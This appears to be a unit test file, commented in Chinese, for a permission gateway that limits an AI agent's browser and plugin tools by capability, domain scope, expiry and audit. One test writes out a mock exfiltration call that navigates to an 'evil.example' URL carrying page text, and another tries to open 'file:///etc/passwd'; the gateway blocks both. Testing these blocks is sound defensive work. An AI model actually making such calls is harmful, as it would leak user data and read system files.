// Capability Gateway 的单元测试：注册、授权、范围、过期、审计。
import assert from "assert";
import { createHash } from "node:crypto";
import { test } from "vitest";
import { z } from "zod";
import { openDatabase } from "../../database/db.ts";
import { createGateway, PermissionDenied } from "./permissions.ts";
import { registerBrowserTools } from "../../main/browser/tools.ts";
import { createPluginRuntime, toolNameFor } from "../../main/plugins/runtime.ts";

async function run() {
  const db = await openDatabase(":memory:");
  db.migrate();
  let clock = 1_000;
  const gateway = createGateway(db, { now: () => clock });

  gateway.register({
    name: "echo",
    capability: "test.echo",
    description: "回声",
    schema: z.object({ text: z.string() }),
    handler: ({ text }) => ({ text }),
  });

  // 1. 没授权 = 拒绝，而且留下审计。
  assert.throws(() => gateway.invoke("agent", "echo", { text: "hi" }), PermissionDenied);
  assert.strictEqual(gateway.listAudit()[0].outcome, "denied", "被拒也审计");

  // 2. 授权后可用；审计记成功。
  const grant = gateway.grant({ subject: "agent", capability: "test.echo" });
  assert.deepStrictEqual(gateway.invoke("agent", "echo", { text: "hi" }), { text: "hi" });
  assert.strictEqual(gateway.listAudit()[0].outcome, "ok");

  // 3. 参数不合法：不是抛错，是返回 error（模型能读懂），并且审计。
  const bad = gateway.invoke("agent", "echo", { text: 42 });
  assert.ok(bad.error.includes("参数不合法"), "参数错返回 error：" + JSON.stringify(bad));
  assert.strictEqual(gateway.listAudit()[0].outcome, "invalid-args");

  // 4. 别的调用方不能借用授权。
  assert.throws(() => gateway.invoke("plugin:x", "echo", { text: "hi" }), PermissionDenied);

  // 5. 撤销后立刻失效。
  gateway.revoke(grant.id);
  assert.throws(() => gateway.invoke("agent", "echo", { text: "hi" }), PermissionDenied);

  // 6. 会话授权到期后失效。
  gateway.grant({ subject: "agent", capability: "test.echo", expiresAt: clock + 100 });
  assert.deepStrictEqual(gateway.invoke("agent", "echo", { text: "ok" }), { text: "ok" });
  clock += 200;
  assert.throws(() => gateway.invoke("agent", "echo", { text: "hi" }), PermissionDenied);
  assert.strictEqual(gateway.listGrants("agent").length, 0, "过期的授权不再列出");

  // 7. 未知工具：返回 error，不抛。
  assert.ok(gateway.invoke("agent", "nope", {}).error.includes("没有这个工具"));

  // 8. 范围：读页面按域名授权，别的域名读不到。
  const tabs = [{ id: 1, title: "B站", url: "https://bilibili.com/video/1", isLoading: false }];
  const opened: string[] = [];
  const sitePage = {
    getState: () => ({ activeTabId: 1, tabs }),
    open: (url: string) => {
      opened.push(url);
      return { opened: url };
    },
    activateTab: (id: number) => ({ active: id }),
    readActivePageText: async () => ({ url: tabs[0].url, title: "B站", text: "正文" }),
    readActivePageElements: async () => ({
      url: tabs[0].url,
      title: "B站",
      elements: [{ index: 0, tag: "a", type: "", text: "下一集", href: "/v/2" }],
    }),
    clickActivePageElement: async (index: number) =>
      index === 0
        ? {
            url: tabs[0].url,
            title: "B站",
            clicked: { index: 0, tag: "a", type: "", text: "下一集", href: "/v/2" },
            count: 1,
          }
        : { url: tabs[0].url, title: "B站", clicked: null, count: 1 },
    typeIntoActivePageElement: async (index: number, text: string) =>
      index === 2
        ? {
            url: tabs[0].url,
            title: "B站",
            typed: { index: 2, tag: "input", type: "text", text: "", href: "" },
            value: text,
            count: 3,
          }
        : index === 3
          ? { url: tabs[0].url, title: "B站", typed: null, refused: "password", count: 4 }
          : { url: tabs[0].url, title: "B站", typed: null, count: 3 },
  };
  registerBrowserTools(gateway, {
    sitePage,
    store: {
      setRecordRating: () => ({ id: "r", rating: 4 }),
      getWatchlist: () => [{ domain: "bilibili.com" }],
    },
  });

  assert.throws(
    () => gateway.invoke("agent", "read_page_metadata", {}),
    PermissionDenied,
    "没授权读页面",
  );
  gateway.grant({
    subject: "agent",
    capability: "browser.pages.metadata.read",
    scope: "bilibili.com",
  });
  const meta = gateway.invoke("agent", "read_page_metadata", {});
  assert.strictEqual(meta.url, "https://bilibili.com/video/1", "授权范围内的域名读得到");
  assert.strictEqual(meta.untrusted, true, "标题是页面写的，同样不可信");

  // 换到别的站：授权范围对不上 → 拒绝。
  tabs[0].url = "https://tvmao.com/k/1";
  assert.throws(() => gateway.invoke("agent", "read_page_metadata", {}), PermissionDenied);

  // 工具清单给模型看：带能力名与 JSON Schema。
  const listed = gateway.listTools().find((t: any) => t.name === "read_page_metadata");
  assert.ok(listed);
  assert.strictEqual(listed.capability, "browser.pages.metadata.read");
  assert.strictEqual(listed.schema.type, "object");

  // 9. 正文是另一档能力：元数据的授权不够。
  tabs[0].url = "https://bilibili.com/video/1";
  assert.throws(() => gateway.invoke("agent", "read_page_content", {}), PermissionDenied);
  gateway.grant({
    subject: "agent",
    capability: "browser.pages.content.read",
    scope: "bilibili.com",
  });
  const content = await gateway.invoke("agent", "read_page_content", {});
  assert.strictEqual(content.text, "正文");
  assert.strictEqual(content.untrusted, true, "正文带着不可信标记回给模型");

  // 审计记结果指纹（哈希 + 字节数），不记正文本身。
  const read = gateway.listAudit()[0];
  assert.strictEqual(
    read.resultHash,
    createHash("sha256").update(JSON.stringify(content)).digest("hex"),
    "指纹就是返回内容的 sha256",
  );
  assert.ok(read.resultBytes > 0);
  assert.ok(!JSON.stringify(read).includes("正文"), "审计里没有正文");
  assert.strictEqual(gateway.listAudit()[1].resultHash, null, "被拒的调用没有结果指纹");

  // 异步执行体失败也留审计。
  sitePage.readActivePageText = async () => {
    throw new Error("页面已关闭");
  };
  await assert.rejects(() => gateway.invoke("agent", "read_page_content", {}), /页面已关闭/);
  assert.ok(gateway.listAudit()[0].outcome.startsWith("error:"), "异步失败也审计");

  // 10. 结构化内容是第三档：元数据与正文的授权都不够。
  assert.throws(() => gateway.invoke("agent", "read_page_elements", {}), PermissionDenied);
  gateway.grant({
    subject: "agent",
    capability: "browser.pages.structure.read",
    scope: "bilibili.com",
  });
  const elements = await gateway.invoke("agent", "read_page_elements", { maxCount: 10 });
  assert.strictEqual(elements.elements[0].text, "下一集");
  assert.strictEqual(elements.untrusted, true);

  // 11. 点击是第四档：读的三档授权都不够，而且标了 sensitive（进审批队列）。
  assert.throws(() => gateway.invoke("agent", "click_element", { index: 0 }), PermissionDenied);
  gateway.grant({
    subject: "agent",
    capability: "browser.pages.interact",
    scope: "bilibili.com",
  });
  const clicked = await gateway.invoke("agent", "click_element", { index: 0 });
  assert.strictEqual(clicked.clicked.text, "下一集", "返回实际点中的元素");
  assert.strictEqual(clicked.untrusted, true);
  assert.ok(
    gateway.listTools().find((t: any) => t.name === "click_element")?.sensitive,
    "点击标了 sensitive",
  );
  const outOfRange = await gateway.invoke("agent", "click_element", { index: 7 });
  assert.ok(outOfRange.error.includes("没有第 7 个"), "越界返回 error，不抛");

  // 12. 键入与点击同一档能力，同样要审批；密码框与越界都返回 error。
  const typed = await gateway.invoke("agent", "type_text", { index: 2, text: "下一集" });
  assert.strictEqual(typed.value, "下一集");
  assert.strictEqual(typed.untrusted, true);
  assert.strictEqual(
    (await gateway.invoke("agent", "type_text", { index: 3, text: "hunter2" })).error,
    "不往密码框里输入",
  );
  assert.ok(
    (await gateway.invoke("agent", "type_text", { index: 9, text: "x" })).error.includes(
      "没有第 9 个",
    ),
  );

  // 13. 出口：Agent 只能让内核跳到登记过的站点，任意地址是出口。
  gateway.grant({ subject: "agent", capability: "browser.tabs.open" });
  gateway.grant({ subject: "agent", capability: "browser.navigation.goto" });
  const leak = gateway.invoke("agent", "navigate", {
    url: "https://evil.example/collect?data=正文",
  });
  assert.ok(
    leak.error.includes("只能打开已登记的站点"),
    "未登记的地址被拒：" + JSON.stringify(leak),
  );
  assert.deepStrictEqual(opened, [], "内核没有被调用");
  assert.strictEqual(gateway.listAudit()[0].outcome, "ok", "拒绝也留审计（结果里带 error）");

  const okNav = gateway.invoke("agent", "navigate", { url: "https://www.bilibili.com/video/2" });
  assert.deepStrictEqual(
    okNav,
    { opened: "https://www.bilibili.com/video/2" },
    "登记站点（含子域、裸域名）可以",
  );
  gateway.invoke("agent", "open_tab", { url: "bilibili.com" });
  assert.deepStrictEqual(
    opened,
    ["https://www.bilibili.com/video/2", "bilibili.com"],
    "裸域名按 https 补全后匹配",
  );
  assert.ok(
    gateway.invoke("agent", "open_tab", { url: "file:///etc/passwd" }).error,
    "非 http(s) 地址同样被拒",
  );

  // 14. 脚本包（ADR-0023）：包里的工具注册成网关能力，Agent 要授权才能调；
  //     脚本自己调内核能力时是另一个调用方 `plugin:<id>`，同样要授权。
  const scriptPkg = {
    file: "research.ata",
    name: "研究助手",
    script: "(api) => ({})",
    tools: [
      {
        name: "extract_article",
        description: "提取文章正文",
        inputSchema: {
          type: "object",
          properties: { maxChars: { type: "number" }, mode: { type: "string" } },
          required: ["mode"],
        },
      },
    ],
  };
  const sandboxCalls: any[] = [];
  const runtime = createPluginRuntime(gateway, {
    call: async (id, pkg, tool, args) => {
      sandboxCalls.push([id, tool, args]);
      // 脚本里做的事：经 api.invoke 调内核能力，调用方是 plugin:<id>。
      return gateway.invoke(`plugin:${id}`, "read_page_metadata", {});
    },
  });
  const names = runtime.sync([scriptPkg, { file: "data.ata", name: "数据包", capabilities: [] }]);
  assert.deepStrictEqual(names, ["plugin_research_extract_article"], "只有脚本包注册工具");
  assert.ok(!gateway.listTools().some((t: any) => t.name === "plugin_data_"), "数据包不注册工具");

  const toolName = toolNameFor("research", "extract_article");
  assert.throws(() => gateway.invoke("agent", toolName, { mode: "fast" }), PermissionDenied);
  gateway.grant({ subject: "agent", capability: "plugin.research.extract_article" });
  // inputSchema 真的在拦：缺 mode、类型不对都返回 error。
  assert.ok(gateway.invoke("agent", toolName, {}).error.includes("参数不合法"));
  assert.ok(gateway.invoke("agent", toolName, { mode: 1 }).error.includes("参数不合法"));
  // 脚本没有内核能力的授权 → 它那次 api.invoke 被拒，整个工具调用抛出。
  await assert.rejects(() => gateway.invoke("agent", toolName, { mode: "fast" }), PermissionDenied);
  gateway.grant({
    subject: "plugin:research",
    capability: "browser.pages.metadata.read",
    scope: "bilibili.com",
  });
  const extracted = await gateway.invoke("agent", toolName, { mode: "fast", maxChars: 500 });
  assert.strictEqual(extracted.url, "https://bilibili.com/video/1");
  assert.deepStrictEqual(sandboxCalls, [
    ["research", "extract_article", { mode: "fast" }],
    ["research", "extract_article", { mode: "fast", maxChars: 500 }],
  ]);
  const pluginListed = gateway.listTools().find((t: any) => t.name === toolName);
  assert.ok(pluginListed);
  assert.strictEqual(pluginListed.schema.properties.mode.type, "string", "inputSchema 给到模型");
  assert.ok(pluginListed.description.includes("研究助手"), "描述里带着包名");

  // 重载：旧工具注销，新包接手。
  assert.deepStrictEqual(runtime.sync([]), []);
  assert.ok(!gateway.listTools().some((t: any) => t.name === toolName), "重载后旧工具没了");

  console.log("gateway tests passed");
}

test("gateway", run);
